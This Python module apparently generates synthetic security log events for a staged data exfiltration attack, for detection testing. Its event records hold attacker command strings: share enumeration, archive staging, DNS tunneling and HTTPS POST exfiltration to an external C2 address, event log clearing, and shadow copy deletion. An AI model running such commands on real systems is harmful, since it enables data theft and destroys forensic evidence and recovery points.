"""
Data Exfiltration Scenario
===========================
Simulates a complete data exfiltration attack chain:

  Phase 1: Internal network reconnaissance (SMB share enumeration, ping sweep)
  Phase 2: Data staging (large file creation, bulk copy to temp location)
  Phase 3: Exfiltration via DNS tunneling or HTTPS POST to external IP
  Phase 4: Log cleanup / anti-forensics (event log clearing, VSS deletion)

MITRE ATT&CK Techniques:
  T1135    Network Share Discovery
  T1083    File and Directory Discovery
  T1005    Data from Local System
  T1039    Data from Network Shared Drive
  T1074.001 Data Staged: Local Data Staging
  T1048.003 Exfiltration Over Alternative Protocol: DNS
  T1048.002 Exfiltration Over C2 Channel: HTTPS
  T1070.001 Indicator Removal: Clear Windows Event Logs
  T1490    Inhibit System Recovery (VSS deletion)
"""

import random
from datetime import datetime, timedelta
from typing import Any, Dict, List, Optional

from splunkforge.generators.auth_events import AuthEventGenerator
from splunkforge.generators.endpoint_events import EndpointEventGenerator
from splunkforge.generators.network_events import NetworkEventGenerator
from splunkforge.generators.sysmon_events import SysmonEventGenerator
from splunkforge.generators.base_generator import SecurityEvent
from splunkforge.scenarios.scenario_engine import ScenarioResult
from splunkforge.utils import (
    get_logger,
    random_external_ip,
    random_internal_ip,
    random_username,
    random_hostname,
    now_utc,
    random_hex,
)

logger = get_logger("scenarios.data_exfiltration")

# Sensitive file paths that attackers typically target
_SENSITIVE_SHARES = [
    r"\\FILESVR-001\Finance$\Q4_Report.xlsx",
    r"\\FILESVR-001\HR$\employee_database.csv",
    r"\\DC-0001\SYSVOL\Corp\scripts\deploy.ps1",
    r"\\FILESVR-002\Legal$\contracts_2024.zip",
    r"\\DBSVR-001\Backup$\db_dump_full.sql",
    r"\\FILESVR-001\IT$\network_diagrams.vsdx",
]


class DataExfiltrationScenario:
    """
    Data exfiltration scenario simulator.

    Models an insider or compromised account collecting sensitive data
    from network shares, staging it locally, and exfiltrating via
    DNS tunneling or HTTP/HTTPS to an external IP.
    """

    SCENARIO_NAME = "data_exfiltration"

    def run(
        self,
        start_time: Optional[datetime] = None,
        exfil_method: str = "dns",
        target_count: int = 1,
        attacker_ip: Optional[str] = None,
        src_host: Optional[str] = None,
        username: Optional[str] = None,
        **kwargs: Any,
    ) -> ScenarioResult:
        """
        Execute the data exfiltration scenario.

        Args:
            start_time: Scenario start time.
            exfil_method: Exfiltration method: 'dns' or 'http'.
            target_count: Number of file targets to simulate staging.
            attacker_ip: External C2 / exfil server IP.
            src_host: Internal host performing the exfil.
            username: Compromised username.

        Returns:
            ScenarioResult with all attack events.
        """
        if start_time is None:
            start_time = now_utc() - timedelta(hours=2)

        c2_ip = attacker_ip or random_external_ip()
        src = src_host or random_hostname(prefix="WKSTN")
        user = username or random_username()

        ep_gen = EndpointEventGenerator(default_host=src)
        net_gen = NetworkEventGenerator()
        sysmon_gen = SysmonEventGenerator(default_host=src)
        auth_gen = AuthEventGenerator()

        all_events: List[SecurityEvent] = []
        current_time = start_time

        logger.info(
            "[Data Exfil] Src host: %s user: %s | C2: %s | Method: %s",
            src, user, c2_ip, exfil_method
        )

        # ------------------------------------------------------------------
        # Phase 1: Internal Reconnaissance
        # ------------------------------------------------------------------
        logger.info("[Phase 1] Internal network recon")

        # SMB share enumeration via net view
        net_view = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="net.exe",
            command_line="net view /all /domain",
            user=user,
            host=src,
            malicious=True,
        )
        all_events.append(net_view)
        current_time += timedelta(seconds=random.uniform(5, 20))

        # Ping sweep via PowerShell
        ping_sweep = ep_gen.generate_powershell(
            timestamp=current_time,
            script_block="1..254 | ForEach-Object { Test-Connection -Count 1 -ComputerName \"10.10.1.$_\" -ErrorAction SilentlyContinue } | Where-Object { $_.StatusCode -eq 0 }",
            malicious=True,
        )
        all_events.append(ping_sweep)
        current_time += timedelta(minutes=random.uniform(1, 3))

        # WMI to find file servers
        wmi_recon = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="wmic.exe",
            command_line="wmic /node:10.10.1.50 share get name,path",
            user=user,
            host=src,
            malicious=True,
        )
        all_events.append(wmi_recon)
        current_time += timedelta(minutes=random.uniform(1, 3))

        # ------------------------------------------------------------------
        # Phase 2: Data Staging
        # ------------------------------------------------------------------
        logger.info("[Phase 2] Accessing shares and staging data")

        # Access sensitive shares
        for share in random.sample(_SENSITIVE_SHARES, min(3, len(_SENSITIVE_SHARES))):
            share_access = auth_gen.generate_event(
                timestamp=current_time,
                event_id=5140,  # Network share access
                src_ip=random_internal_ip(),
                target_user=user,
                logon_type=3,
                malicious=True,
            )
            share_access.data["ShareName"] = share.split("\\")[3] if "\\" in share else share
            share_access.data["ShareLocalPath"] = share
            share_access.data["ObjectType"] = "File"
            all_events.append(share_access)
            current_time += timedelta(seconds=random.uniform(10, 60))

        # Copy files to staging directory
        xcopy_stage = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="robocopy.exe",
            command_line=r"robocopy \\FILESVR-001\Finance$ C:\Temp\staging /E /NFL /NDL",
            user=user,
            host=src,
            malicious=True,
        )
        all_events.append(xcopy_stage)
        current_time += timedelta(minutes=random.uniform(2, 8))

        # Create archive of staged data
        archive_event = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="7z.exe",
            command_line=r"7z.exe a -tzip -p{password} C:\Temp\archive.zip C:\Temp\staging\*".format(
                password=random_hex(12)
            ),
            user=user,
            host=src,
            malicious=True,
        )
        all_events.append(archive_event)
        current_time += timedelta(minutes=random.uniform(1, 3))

        # Sysmon file create event for the archive
        archive_sysmon = sysmon_gen.generate_file_create(
            timestamp=current_time,
            target_filename=r"C:\Temp\archive.zip",
            process="7z.exe",
            malicious=True,
        )
        archive_sysmon.data["file_size"] = random.randint(50000000, 2000000000)  # 50MB – 2GB
        all_events.append(archive_sysmon)
        current_time += timedelta(seconds=random.uniform(30, 120))

        # ------------------------------------------------------------------
        # Phase 3: Exfiltration
        # ------------------------------------------------------------------
        logger.info("[Phase 3] Exfiltrating data via %s", exfil_method.upper())

        if exfil_method == "dns":
            # DNS tunneling burst (50-100 queries with encoded subdomains)
            dns_events = net_gen.generate_dns_tunneling_burst(
                src_ip=random_internal_ip(),
                count=random.randint(50, 100),
                start_time=current_time,
            )
            all_events.extend(dns_events)
            current_time += timedelta(minutes=random.uniform(5, 15))

            # Also show the process initiating the DNS queries
            dns_proc = sysmon_gen.generate_process_create(
                timestamp=current_time,
                image="C:\\Temp\\dnsclient.exe",
                command_line=f"C:\\Temp\\dnsclient.exe -server {c2_ip} -data C:\\Temp\\archive.zip",
                malicious=True,
            )
            all_events.append(dns_proc)

        else:
            # HTTP POST exfiltration
            http_exfil = net_gen.generate_proxy(
                timestamp=current_time,
                src_ip=random_internal_ip(),
                url=f"https://{c2_ip}/upload",
                method="POST",
                status_code=200,
                user_agent="python-requests/2.28.0",
                malicious=True,
            )
            http_exfil.data["bytes_out"] = random.randint(50000000, 500000000)
            http_exfil.severity = "critical"
            all_events.append(http_exfil)

            current_time += timedelta(seconds=random.uniform(5, 30))

            # C2 network connection
            c2_conn = sysmon_gen.generate_network_connect(
                timestamp=current_time,
                dst_ip=c2_ip,
                dst_port=443,
                process="C:\\Temp\\exfil.exe",
                malicious=True,
            )
            all_events.append(c2_conn)

        current_time += timedelta(minutes=random.uniform(3, 10))

        # ------------------------------------------------------------------
        # Phase 4: Log Cleanup / Anti-Forensics
        # ------------------------------------------------------------------
        logger.info("[Phase 4] Anti-forensics - clearing logs")

        # Clear Windows Event Logs
        wevtutil = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="wevtutil.exe",
            command_line="wevtutil.exe cl Security",
            user=user,
            host=src,
            malicious=True,
        )
        wevtutil.severity = "critical"
        all_events.append(wevtutil)
        current_time += timedelta(seconds=random.uniform(5, 15))

        wevtutil2 = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="wevtutil.exe",
            command_line="wevtutil.exe cl System",
            user=user,
            host=src,
            malicious=True,
        )
        all_events.append(wevtutil2)
        current_time += timedelta(seconds=random.uniform(5, 15))

        # Delete VSS shadow copies
        vss_delete = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="vssadmin.exe",
            command_line="vssadmin.exe delete shadows /all /quiet",
            user=user,
            host=src,
            malicious=True,
        )
        vss_delete.severity = "critical"
        all_events.append(vss_delete)
        current_time += timedelta(seconds=random.uniform(10, 30))

        # Delete staging directory
        cleanup = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="cmd.exe",
            command_line=r"cmd.exe /c del /f /s /q C:\Temp\staging\* && rmdir /s /q C:\Temp\staging",
            user=user,
            host=src,
            malicious=True,
        )
        all_events.append(cleanup)

        all_events.sort(key=lambda e: e.timestamp)

        metadata = {
            "c2_ip": c2_ip,
            "src_host": src,
            "username": user,
            "exfil_method": exfil_method,
            "phases": [
                "internal_recon", "data_staging",
                "exfiltration", "log_cleanup"
            ],
            "mitre_techniques": [
                "T1135", "T1083", "T1005", "T1039",
                "T1074.001", "T1048.003", "T1048.002",
                "T1070.001", "T1490",
            ],
        }

        return ScenarioResult(
            scenario_name=self.SCENARIO_NAME,
            attack_events=all_events,
            benign_events=[],
            metadata=metadata,
            start_time=start_time,
            end_time=all_events[-1].timestamp,
        )
